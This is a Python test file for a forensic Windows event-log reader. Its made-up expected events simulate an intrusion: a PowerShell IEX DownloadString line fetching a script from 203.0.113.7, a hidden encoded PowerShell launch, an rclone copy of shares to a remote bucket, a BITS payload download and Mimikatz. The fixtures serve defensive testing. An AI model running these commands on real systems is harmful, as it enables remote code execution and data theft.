"""Windows event logs: docs/evidence/evtx.js and the logs docs/evidence/evtx.make.js writes.

Everything is made up. Windows itself is the judge of the format:

- tests/data/evtx/types.evtx is a log from the maker with every kind of value in it, and types.windows.json is
  what Windows' own reader (Get-WinEvent) said that log holds. The reader must say the same, to the last digit.
- On Windows the test asks again, about that log and about every other made-up log here, so a change to the
  maker that Windows would not read is caught.

After a change to the maker or to typesLog() in evidence_evtx.js, on Windows:

    node tests/evidence_evtx.js . <any folder> --write
    python tests/test_evidence_evtx.py --ask-windows
"""
from __future__ import annotations

import base64
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
import zlib
from datetime import datetime, timezone
from pathlib import Path
from xml.etree import ElementTree

ROOT = Path(__file__).resolve().parent.parent
DATA = ROOT / "tests" / "data" / "evtx"
T = int(datetime(2026, 3, 13, 23, 41, tzinfo=timezone.utc).timestamp())
SID = "S-1-5-21-1111111111-2222222222-3333333333-1001"
POWERSHELL = shutil.which("powershell") or shutil.which("pwsh")
KINDS = {"logon", "logon-failed", "logon-as", "account", "group", "log-cleared", "process", "task", "task-ran", "service-installed",
         "service-stopped", "share", "power", "rdp-in", "rdp-out", "powershell", "defender-found", "defender-off", "defender-exclusion",
         "download", "connection", "file-made", "dns"}

# What each made-up log must give: minutes after T, event number, kind, what, who, path, command, detail.
EXPECTED = {
    "Security.evtx": [
        (0, 4624, "logon", "Signed in by Remote Desktop", "FS01\\j.example", "", None, "From 203.0.113.7, workstation WKS-7, with administrator rights"),
        (1, 4624, "logon", "Signed in at the keyboard", "FS01\\j.example", "", None, "From 127.0.0.1, workstation FS01"),
        (2, 4624, "logon", "Signed in over the network", "EXAMPLE\\j.example", "", None, "From 198.51.100.20"),
        (3, 4624, "logon", "Unlocked the computer", "FS01\\j.example", "", None, ""),
        (4, 4624, "logon", "Signed in at the keyboard with a cached password", "FS01\\j.example", "", None, ""),
        (5, 4624, "logon", "Signed in to run a scheduled task", "FS01\\svc_backup", "", None, ""),
        (6, 4624, "logon", "Signed in with other credentials for the network", "FS01\\j.example", "", None, ""),
        (7, 4624, "logon", "Signed in (logon type 42)", "FS01\\j.example", "", None, ""),
        # minutes 8 to 13 are services, the computer's own account and the window manager signing in: left out
        (14, 4625, "logon-failed", "Failed to sign in over the network", "FS01\\administrator", "", None, "Wrong password, from 203.0.113.7, workstation KALI"),
        (15, 4625, "logon-failed", "Failed to sign in by Remote Desktop", "guest", "", None, "The account is locked out, from 203.0.113.7"),
        (16, 4648, "logon-as", "Signed in with other credentials", "FS01\\j.example", "C:\\Windows\\System32\\mstsc.exe", None, "As EXAMPLE\\svc_backup, to FS02.example.test"),
        (17, 4720, "account", "Account created", "FS01\\j.example", "", None, "FS01\\helpdesk2, S-1-5-21-1111111111-2222222222-3333333333-1105"),
        (18, 4722, "account", "Account enabled", "FS01\\j.example", "", None, "FS01\\helpdesk2, S-1-5-21-1111111111-2222222222-3333333333-1105"),
        (19, 4724, "account", "Account password reset", "FS01\\j.example", "", None, "FS01\\Administrator, S-1-5-21-1111111111-2222222222-3333333333-500"),
        (20, 4726, "account", "Account deleted", "FS01\\j.example", "", None, "FS01\\helpdesk2, S-1-5-21-1111111111-2222222222-3333333333-1105"),
        (21, 4732, "group", "Added to a group", "FS01\\j.example", "", None, "S-1-5-21-1111111111-2222222222-3333333333-1105 added to Builtin\\Administrators"),
        (22, 4728, "group", "Added to a group", "FS01\\j.example", "", None, "CN=helpdesk2,CN=Users,DC=example,DC=test added to EXAMPLE\\Domain Admins"),
        (23, 4756, "group", "Added to a group", "FS01\\j.example", "", None, "CN=helpdesk2,CN=Users,DC=example,DC=test added to EXAMPLE\\Enterprise Admins"),
        (24, 4688, "process", "Program started", "FS01\\j.example", "C:\\Users\\Public\\rclone.exe", "rclone.exe copy D:\\Shares remote:bucket --config C:\\Users\\Public\\rclone.conf", "Started by C:\\Windows\\System32\\cmd.exe, as administrator"),
        (25, 4688, "process", "Program started", "EXAMPLE\\svc_backup", "C:\\Windows\\System32\\whoami.exe", None, "Asked for by EXAMPLE\\FS01$"),
        (26, 4698, "task", "Scheduled task created", "FS01\\j.example", "C:\\ProgramData\\update.exe", "C:\\ProgramData\\update.exe -k \"quiet\" & exit", "\\Updater"),
        (27, 4702, "task", "Scheduled task changed", "FS01\\j.example", "%windir%\\system32\\defrag.exe", None, "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag"),
        (28, 4697, "service-installed", "Service installed", "FS01\\j.example", "%SystemRoot%\\PSEXESVC.exe", "%SystemRoot%\\PSEXESVC.exe -accepteula", "PSEXESVC, runs as LocalSystem, starts when asked"),
        (29, 5140, "share", "Shared folder opened", "FS01\\j.example", "C:\\", None, "\\\\*\\C$, from 203.0.113.7"),
        (30, 1102, "log-cleared", "Security log cleared", "FS01\\j.example", "", None, ""),
    ],
    "System.evtx": [
        (0, 7045, "service-installed", "Service installed", SID, "%SystemRoot%\\PSEXESVC.exe", None, "PSEXESVC, runs as LocalSystem, demand start, user mode service"),
        (1, 7045, "service-installed", "Service installed", "SYSTEM", "C:\\Program Files\\Updater\\up.exe", "\"C:\\Program Files\\Updater\\up.exe\" /service --quiet", "Updater, runs as LocalSystem, auto start, user mode service"),
        (2, 104, "log-cleared", "Application log cleared", "FS01\\j.example", "", None, ""),
        (3, 6005, "power", "Computer started", "", "", None, "The event log service started"),
        (4, 6006, "power", "Computer shut down", "", "", None, "The event log service stopped"),
        (5, 1074, "power", "Restart asked for", "FS01\\j.example", "C:\\Windows\\system32\\shutdown.exe", None, "No title for this reason could be found, back in five"),
        (6, 12, "power", "Computer started", "", "", None, "Windows 10.0.20348 started"),
        (7, 13, "power", "Computer shut down", "", "", None, "Windows shut down"),
        # minute 8 is event 12 of another program; 11 and 12 are a service starting and one that is not protection
        (9, 7036, "service-stopped", "Protection service stopped", "", "", None, "Windows Defender Antivirus Service"),
        (10, 7036, "service-stopped", "Protection service stopped", "", "", None, "Windows Firewall"),
    ],
    "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx": [
        (0, 21, "rdp-in", "Remote Desktop session started", "FS01\\j.example", "", None, "From 203.0.113.7, session 3"),
        (1, 22, "rdp-in", "Remote Desktop session ready", "FS01\\j.example", "", None, "From 203.0.113.7, session 3"),
        (2, 24, "rdp-in", "Remote Desktop session disconnected", "FS01\\j.example", "", None, "From 203.0.113.7, session 3"),
        (3, 25, "rdp-in", "Remote Desktop session reconnected", "FS01\\j.example", "", None, "From 198.51.100.20, session 3"),
        (4, 23, "rdp-in", "Remote Desktop session signed out", "FS01\\j.example", "", None, "From 198.51.100.20, session 3"),
        # the rest are sessions at the computer itself
    ],
    "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx": [
        (0, 1149, "rdp-in", "Remote Desktop connection accepted", "FS01\\j.example", "", None, "From 203.0.113.7"),
    ],
    "Microsoft-Windows-TerminalServices-RDPClient%4Operational.evtx": [
        (0, 1024, "rdp-out", "Remote Desktop connection to another computer started", SID, "", None, "To FS02.example.test"),
        (1, 1102, "rdp-out", "Remote Desktop connected to another computer", SID, "", None, "To 198.51.100.30"),
    ],
    "Microsoft-Windows-PowerShell%4Operational.evtx": [
        (0, 4104, "powershell", "PowerShell script ran", SID, "", "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\r\n\r\n   # then\twait", "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1') # then wait"),
        # a script written as three events, out of order: one line, when the last part came
        (3, 4104, "powershell", "PowerShell script ran", SID, "C:\\Users\\Public\\run.ps1", "first;second;third", "first;second;third"),
        # a script whose second part is missing: what there is of it, cut to 4,000 characters and to 300
        (4, 4104, "powershell", "PowerShell script ran", SID, "", "x" * 4000, "x" * 300),
    ],
    "Windows PowerShell.evtx": [
        # four events 600 and a 400 for the same start are one line; a start with no 400 is its first 600
        (3, 400, "powershell", "PowerShell started", "", "powershell.exe", "powershell.exe -nop -w hidden -enc SQBFAFgA", "ConsoleHost, version 5.1.20348.1, engine version 2.0"),
        (5, 600, "powershell", "PowerShell started", "", "C:\\Windows\\system32\\wsmprovhost.exe", "C:\\Windows\\system32\\wsmprovhost.exe -Embedding", "ServerRemoteHost, version 1.0.0.0"),
    ],
    "Microsoft-Windows-Windows Defender%4Operational.evtx": [
        (0, 1116, "defender-found", "Defender found a threat", "FS01\\j.example", "C:\\Users\\Public\\mimikatz.exe", None, "HackTool:Win32/Mimikatz.D, High, Tool, action: Not Applicable"),
        (1, 1117, "defender-found", "Defender acted on a threat", "FS01\\j.example", "C:\\Users\\Public\\tools.zip", None, "HackTool:Win32/Mimikatz.D, High, Tool, action: Quarantine"),
        (2, 5001, "defender-off", "Defender real-time protection turned off", "", "", None, ""),
        (3, 5010, "defender-off", "Defender spyware scanning turned off", "", "", None, ""),
        (4, 5012, "defender-off", "Defender virus scanning turned off", "", "", None, ""),
        (5, 5007, "defender-exclusion", "Defender exclusion added", "", "C:\\Users\\Public", None, "Folder or file"),
        (6, 5007, "defender-exclusion", "Defender exclusion removed", "", ".ps1", None, "File ending"),
        # minute 7 is a setting that is not an exclusion
    ],
    "Microsoft-Windows-TaskScheduler%4Operational.evtx": [
        (0, 106, "task", "Scheduled task registered", "FS01\\j.example", "", None, "\\Updater"),
        (1, 200, "task-ran", "Scheduled task started a program", "", "C:\\ProgramData\\update.exe", None, "\\Updater"),
    ],
    "Microsoft-Windows-Bits-Client%4Operational.evtx": [
        (0, 59, "download", "Background download started", SID, "", None, "http://203.0.113.7/payload.bin"),
    ],
    "Microsoft-Windows-Sysmon%4Operational.evtx": [
        (0, 1, "process", "Program started", "FS01\\j.example", "C:\\Users\\Public\\rclone.exe", "\"C:\\Users\\Public\\rclone.exe\" copy D:\\Shares remote:bucket", "Started by C:\\Windows\\System32\\cmd.exe"),
        (1, 3, "connection", "Network connection made", "FS01\\j.example", "C:\\Users\\Public\\rclone.exe", None, "To 203.0.113.7:443, storage.example.test, tcp"),
        (2, 3, "connection", "Network connection accepted", "NT AUTHORITY\\SYSTEM", "System", None, "From 203.0.113.7:51012 to 10.0.0.5:3389, tcp"),
        (3, 11, "file-made", "File created", "FS01\\j.example", "C:\\Users\\Public\\rclone.conf", None, "By C:\\Windows\\System32\\cmd.exe"),
        (4, 22, "dns", "Name looked up", "FS01\\j.example", "C:\\Users\\Public\\rclone.exe", None, "storage.example.test, answer: 203.0.113.7"),
    ],
}
# What each log is called, how many events it holds and the commonest event numbers.
LOGS = {
    "Security.evtx": ("Security event log", 32, [4624, 14]),
    "System.evtx": ("System event log", 13, [7036, 4]),
    "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx": ("Remote Desktop sessions event log", 9, [23, 3]),
    "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx": ("Remote Desktop connections event log", 2, [261, 1]),
    "Microsoft-Windows-TerminalServices-RDPClient%4Operational.evtx": ("Remote Desktop client event log", 2, [1024, 1]),
    "Microsoft-Windows-PowerShell%4Operational.evtx": ("PowerShell script event log", 6, [4104, 5]),
    "Windows PowerShell.evtx": ("Windows PowerShell event log", 8, [600, 6]),
    "Microsoft-Windows-Windows Defender%4Operational.evtx": ("Windows Defender event log", 8, [5007, 3]),
    "Microsoft-Windows-TaskScheduler%4Operational.evtx": ("Task Scheduler event log", 3, [102, 1]),
    "Microsoft-Windows-Bits-Client%4Operational.evtx": ("Background downloads (BITS) event log", 2, [59, 1]),
    "Microsoft-Windows-Sysmon%4Operational.evtx": ("Sysmon event log", 6, [3, 2]),
}

# Asks Windows what is in every log in a folder: a line for each file, then one for each event.
ASK = r"""
$ErrorActionPreference = 'Stop'
$b64 = { param($s) if ($null -eq $s) { '' } else { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$s)) } }
Get-ChildItem -LiteralPath $env:TRAWL_EVTX_FOLDER -Filter *.evtx | ForEach-Object {
  "FILE`t" + (& $b64 $_.Name)
  Get-WinEvent -Path $_.FullName -Oldest | ForEach-Object {
    $level = if ($null -eq $_.Level) { '' } else { $_.Level }
    @($_.RecordId, $_.Id, $_.TimeCreated.ToUniversalTime().Ticks, $level, (& $b64 $_.ProviderName), (& $b64 $_.LogName), (& $b64 $_.MachineName), (& $b64 $_.UserId), (& $b64 $_.ToXml())) -join "`t"
  }
}
"""


def plain(tag: str) -> str:
    return tag.rsplit("}", 1)[-1]


def values_of(xml: str) -> list:
    """An event's values as the reader lists them: name, text, name, text. A value is an element with no element
    inside it, named by its Name, by its own name, or by nothing (None); an attribute is a value too."""
    out: list = []

    def walk(node, part: str, depth: int) -> None:
        for key, value in node.attrib.items():
            if not (key == "Name" and plain(node.tag) == "Data"):
                out.extend([plain(key), value])
        if len(node):
            for kid in node:
                walk(kid, part, depth + 1)
            return
        text = node.text or ""
        if part == "EventData" or depth > 3 or text:
            out.extend([node.get("Name") if plain(node.tag) == "Data" else plain(node.tag), text])

    # Windows wrote this XML, from a log made here. It declares nothing, so anything that does is not parsed.
    if "<!DOCTYPE" in xml or "<!ENTITY" in xml:
        raise ValueError("An event's XML declares something")
    for part in ElementTree.fromstring(xml):
        if plain(part.tag) != "System":
            for kid in part:
                walk(kid, plain(part.tag), 3)
    return out


def lines(text):
    """XML has one kind of line end, so that is all that can be compared."""
    return text.replace("\r\n", "\n").replace("\r", "\n") if isinstance(text, str) else text


def ask_windows(folder) -> dict:
    """{file name: [[record, id, t, 100 ns after t, level, provider, channel, computer, account, values], ...]}"""
    done = subprocess.run([POWERSHELL, "-NoProfile", "-NonInteractive", "-Command", ASK], capture_output=True, text=True,
                          env={**os.environ, "TRAWL_EVTX_FOLDER": str(folder)}, timeout=600)
    if done.returncode:
        raise RuntimeError(done.stderr.strip() or done.stdout.strip())
    said = lambda s: base64.b64decode(s).decode("utf-8")
    out: dict = {}
    rows: list = []
    for row in done.stdout.splitlines():
        f = row.split("\t")
        if f[0] == "FILE":
            rows = out.setdefault(said(f[1]), [])
        elif len(f) == 9:
            t, part = divmod(int(f[2]) - 621355968000000000, 10_000_000)
            rows.append([int(f[0]), int(f[1]), t, part, int(f[3]) if f[3] else None, said(f[4]), said(f[5]), said(f[6]), said(f[7]), values_of(said(f[8]))])
    return out


def crc(*parts: bytes) -> int:
    return zlib.crc32(b"".join(parts)) & 0xFFFFFFFF


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class EvtxTests(unittest.TestCase):
    old = False

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.folder = Path(cls.tmp.name) / "made"
        done = subprocess.run(["node", str(ROOT / "tests" / "evidence_evtx.js"), str(ROOT), str(cls.folder)], capture_output=True, text=True, encoding="utf-8")
        if done.returncode == 3:
            cls.old = True
            return
        if done.returncode:
            raise RuntimeError(done.stderr)
        cls.out = json.loads(done.stdout)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def setUp(self):
        if self.old:
            self.skipTest("Node is older than 20")

    def ours(self, name: str) -> list:
        return [[*row[:9], [lines(v) for v in row[9]]] for row in self.out["read"][name]]

    # ---- the format

    def test_the_kept_log_is_what_the_maker_makes(self):
        self.assertTrue(self.out["types"]["made"], "tests/data/evtx/types.evtx is stale: see the top of this file")

    def test_reads_what_windows_reads(self):
        theirs = json.loads((DATA / "types.windows.json").read_text(encoding="utf-8"))
        ours = self.ours("types.evtx")
        self.assertEqual(len(ours), 59)
        self.assertEqual(len(theirs), 59)
        for mine, windows in zip(ours, theirs):
            self.assertEqual(mine, windows)
        self.assertEqual(sum(len(row[9]) // 2 for row in ours), 155)  # values compared

    def test_every_kind_of_value(self):
        d = self.out["typesData"]
        for name, text in {
            "Text": "caf\u00e9 \u4e2d\u6587 \U0001f600 <tag> & \"more\"", "Empty": "", "Ansi": "plain ansi", "Int8": "-5", "UInt8": "200", "Int16": "-1234",
            "UInt16": "65535", "Int32": "-100000", "UInt32": "4000000000", "Int64": "-9007199254740993", "UInt64": "18446744073709551615",
            "Float": "1.5", "Float3": "1.234568e+008", "Double": "3.14159265358979", "Double2": "1e+021", "Double3": "-1.234e-006", "Yes": "true", "No": "false",
            "Bytes": "00017F80FF", "Guid": "{01234567-89ab-cdef-0123-456789abcdef}", "Size": "0x7ffe0000", "Size2": "0x1234567890",
            "File": "2026-03-13T23:41:00.5000000Z", "File0": "1601-01-01T00:00:00.0000000Z", "System": "2026-03-13T23:41:00.2500000Z",
            "Sid": "S-1-5-21-1111111111-2222222222-3333333333-500", "Hex32": "0xc000006d", "Hex64": "0x3e7", "Hex64b": "0xfedcba9876543210", "Nothing": "",
            "Texts": "one, two, , four", "NoTexts": "", "Numbers": "1, 2, 3", "Hexes": "0x10, 0xff", "Bools": "true, false", "Sizes": "0x1, 0x2",
        }.items():
            self.assertEqual(d[name], text, name)
        first = self.out["read"]["types.evtx"][0]
        self.assertEqual(first[:9], [1, 9000, T, 1234567, 2, "Made-Up-Types", "Application", "PC01.example.test", SID])
        # text marked as not to be read as XML is the same text
        self.assertEqual(self.out["cdata"], ["Cd", "x < y && z", "Two", "a <b> c"])

    def test_checksums(self):
        logs = [DATA / "types.evtx", *sorted(self.folder.glob("*.evtx"))]
        self.assertEqual(len(logs), 14)
        for path in logs:
            b = path.read_bytes()
            blocks = (len(b) - 4096) // 65536
            self.assertEqual(len(b), 4096 + blocks * 65536, path.name)
            self.assertEqual(b[:8], b"ElfFile\0")
            last, following, size, minor, major, start, count = struct.unpack_from("<QQIHHHH", b, 16)
            self.assertEqual((last, size, major, start, count), (blocks - 1, 128, 3, 4096, blocks), path.name)
            self.assertEqual(struct.unpack_from("<I", b, 124)[0], crc(b[:120]), path.name)
            events = 0
            for at in range(4096, len(b), 65536):
                c = b[at:at + 65536]
                self.assertEqual(c[:8], b"ElfChnk\0")
                first, last, first_id, last_id, head, last_at, free, check = struct.unpack_from("<QQQQIIII", c, 8)
                self.assertEqual(head, 128)
                self.assertEqual(check, crc(c[512:free]), path.name)
                self.assertEqual(struct.unpack_from("<I", c, 124)[0], crc(c[:120], c[128:512]), path.name)
                p, starts = 512, []
                while p < free:  # every event says how long it is at both ends, and they are numbered from 1
                    magic, length, number = struct.unpack_from("<IIQ", c, p)
                    events += 1
                    self.assertEqual((magic, number), (0x2A2A, events), path.name)
                    self.assertEqual(struct.unpack_from("<I", c, p + length - 4)[0], length)
                    starts.append(p)
                    p += length
                self.assertEqual((p, starts[-1]), (free, last_at), path.name)
                self.assertEqual((first, last, first_id, last_id), (events - len(starts) + 1, events) * 2, path.name)
            self.assertEqual(following, events + 1, path.name)
            self.assertEqual(events, len(self.out["read"][path.name]), path.name)

    @unittest.skipUnless(sys.platform == "win32" and POWERSHELL, "Only Windows can be asked")
    def test_windows_reads_the_made_up_logs(self):
        kept = json.loads((DATA / "types.windows.json").read_text(encoding="utf-8"))
        with tempfile.TemporaryDirectory() as tmp:
            shutil.copy(DATA / "types.evtx", tmp)
            try:
                again = ask_windows(tmp)
            except (RuntimeError, OSError, subprocess.TimeoutExpired) as e:
                self.skipTest(f"Windows cannot be asked here: {e}")
        self.assertEqual(again["types.evtx"], kept)  # what is kept is still what Windows says
        theirs = ask_windows(self.folder)             # from here on a refusal is a failure
        self.assertEqual(sorted(theirs), sorted(self.out["read"]))
        for name, rows in theirs.items():
            ours = self.ours(name)
            self.assertEqual(len(ours), len(rows), name)
            for mine, windows in zip(ours, rows):
                self.assertEqual(mine, windows, name)

    # ---- what the reader says about a log

    def test_events(self):
        self.assertEqual(sorted(self.out["logs"]), sorted(EXPECTED))
        for name, expected in EXPECTED.items():
            got = [((e["t"] - T) // 60, int(e["from"].rsplit(" ", 1)[1]), e["kind"], e["what"], e["who"], e["path"], e.get("command"), e["detail"])
                   for e in self.out["logs"][name]["events"]]
            self.assertEqual(got, expected, name)

    def test_every_event_is_as_agreed(self):
        kinds = set()
        for name, log in self.out["logs"].items():
            for e in log["events"]:
                kinds.add(e["kind"])
                self.assertIsInstance(e["t"], int)
                self.assertGreater(e["t"], 0)
                self.assertTrue(e["what"][0].isupper() and not e["what"].endswith("."), e["what"])
                self.assertLessEqual(len(e["what"]), 60)
                self.assertLessEqual(len(e["detail"]), 300)
                self.assertLessEqual(len(e.get("command", "")), 4000)
                self.assertTrue(e["from"].startswith(name + ", event "), e["from"])
                self.assertLessEqual(set(e), {"t", "kind", "what", "who", "path", "detail", "from", "command"})
                for key in ("who", "path", "detail"):
                    self.assertIsInstance(e[key], str)
        self.assertEqual(kinds, KINDS)  # every kind the reader can give is tested here

    def test_what_a_log_is(self):
        for name, (what, records, commonest) in LOGS.items():
            log = self.out["logs"][name]
            self.assertEqual((log["what"], log["records"], log["notes"]), (what, records, []), name)
            self.assertEqual((log["from"], log["to"]), (T, T + (records - 1) * 60), name)
            self.assertEqual(log["counts"][0], commonest, name)
            self.assertEqual(sum(n for _, n in log["counts"]), records, name)
        # an event with no row is counted and nothing more
        self.assertIn([4672, 1], self.out["logs"]["Security.evtx"]["counts"])
        types = self.out["types"]["result"]
        self.assertEqual((types["what"], types["records"], types["events"], types["notes"]), ("Application event log", 59, 0, []))
        self.assertEqual((types["from"], types["to"]), (T, T + 145))
        self.assertEqual(len(types["counts"]), 40)  # the commonest 40, and no more
        empty = {"what": "Security event log", "records": 0, "from": 0, "to": 0, "notes": ["The log has no events in it."], "events": [], "counts": []}
        self.assertEqual(self.out["cut"]["empty"], empty)
        self.assertEqual(self.out["cut"]["headerOnly"], empty)

    # ---- large logs, and damaged ones

    def test_several_blocks(self):
        several = self.out["several"]
        self.assertEqual(several["size"], 4096 + 13 * 65536)
        self.assertEqual(several["result"], {"what": "Security event log", "records": 1500, "from": T, "to": T + 1499, "notes": [], "events": 1500, "counts": [[4688, 1500]]})
        self.assertEqual(several["first"], {"t": T, "kind": "process", "what": "Program started", "who": "FS01\\user0", "path": "C:\\Windows\\System32\\prog0.exe",
                                            "detail": "Started by C:\\Windows\\explorer.exe", "from": "Security.evtx, event 4688", "command": "prog0.exe "})
        self.assertEqual(several["last"]["path"], "C:\\Windows\\System32\\prog1499.exe")

    def test_in_pieces_of_any_size(self):
        self.assertEqual(sorted(self.out["pieces"]), sorted(["1", "7", "512", "4096", "65535", "65536", "65537", "100000", "random", "reused"]))
        for size, same in self.out["pieces"].items():
            self.assertTrue(same, f"pieces of {size}")

    def test_cut_short(self):
        cut = self.out["cut"]
        self.assertEqual(self.out["threw"], [])
        self.assertEqual((cut["tried"], cut["tooMany"], cut["noNote"]), (168, 0, 0))
        note = "The file ends part-way through, so the events after that are missing."
        self.assertEqual(cut["wholeBlocks"]["notes"], [])
        self.assertEqual(cut["afterTwoBlocks"]["notes"], [note])
        self.assertGreater(cut["afterTwoBlocks"]["records"], cut["wholeBlocks"]["records"])  # the events before the cut are read

    def test_not_a_log(self):
        self.assertEqual(self.out["threw"], [])
        self.assertEqual(self.out["notALog"], {"noise": 6, "headed": 6})
        self.assertTrue(self.out["blockAlone"])

    def test_damage(self):
        self.assertEqual(self.out["threw"], [])
        block = self.out["block"]
        self.assertEqual(block["notes"], ["1 block of the log is damaged and was skipped."])
        self.assertTrue(self.out["blockLost"])  # that block's events and no others
        self.assertLess(block["records"], 1500)
        one = {"records": 1499, "notes": ["1 event could not be read."], "events": 1499}
        self.assertEqual(self.out["event"], one)
        self.assertEqual(self.out["eventStart"], one)
        self.assertEqual(self.out["eventLength"], one)
        self.assertEqual(self.out["changed"]["tried"], 400)
        self.assertLess(self.out["changed"]["slowest"], 5000)

    def test_an_event_that_asks_for_too_much(self):
        greedy = self.out["greedy"]
        self.assertEqual((greedy["changed"], greedy["records"], greedy["notes"]), (1500, 1, ["1 event could not be read."]))
        self.assertLess(greedy["ms"], 5000)
        # sixty of them in a few blocks: every one is counted, and the honest event too if its block was given up on
        block = self.out["greedyBlock"]
        self.assertEqual((block["changed"], block["blocks"]), (400 * block["blocks"], 7))
        self.assertIn((block["records"], block["notes"][-1]), [(1, "60 events could not be read."), (0, "61 events could not be read.")])
        self.assertLess(block["ms"], 5000)

    def test_the_newest_are_kept(self):
        many = self.out["many"]
        self.assertEqual((many["records"], many["events"]), (211000, 200000))
        self.assertEqual(many["notes"], ["11,000 older events were left out of the time line. The newest 200,000 are kept."])
        self.assertTrue(many["sorted"])
        self.assertEqual((many["newest"], many["last"]), (1000, T + 1000999))  # the block given first held the newest
        self.assertEqual((many["from"], many["to"]), (T, T + 1000999))         # how far back the log goes counts every event
        # Every event of this log is one the table reads, which is the slowest a log can be.
        self.assertGreater(many["megabytes"], 100)
        self.assertGreater(many["perSecond"], 5, "megabytes a second")

    def test_what_the_maker_will_not_write(self):
        self.assertEqual(self.out["refused"], {
            "large": "Event 1 is too large for an event log: an event has to fit in 64 KB.",
            "textFirst": "In <Data> text comes before a value. Put the value first, or the text in a value.",
            "plainValue": "An event's own part with no template cannot have values.",
            "kind": "\"nonsense\" is not a kind of value.",
            "sid": "\"j.example\" is not a SID.",
        })


if __name__ == "__main__":
    if "--ask-windows" in sys.argv:
        with tempfile.TemporaryDirectory() as folder:
            shutil.copy(DATA / "types.evtx", folder)
            rows = ask_windows(folder)["types.evtx"]
        text = "[\n" + ",\n".join(json.dumps(row, ensure_ascii=True) for row in rows) + "\n]\n"
        (DATA / "types.windows.json").write_text(text, encoding="utf-8", newline="\n")
        print(f"{len(rows)} events written to {DATA / 'types.windows.json'}")
    else:
        unittest.main()
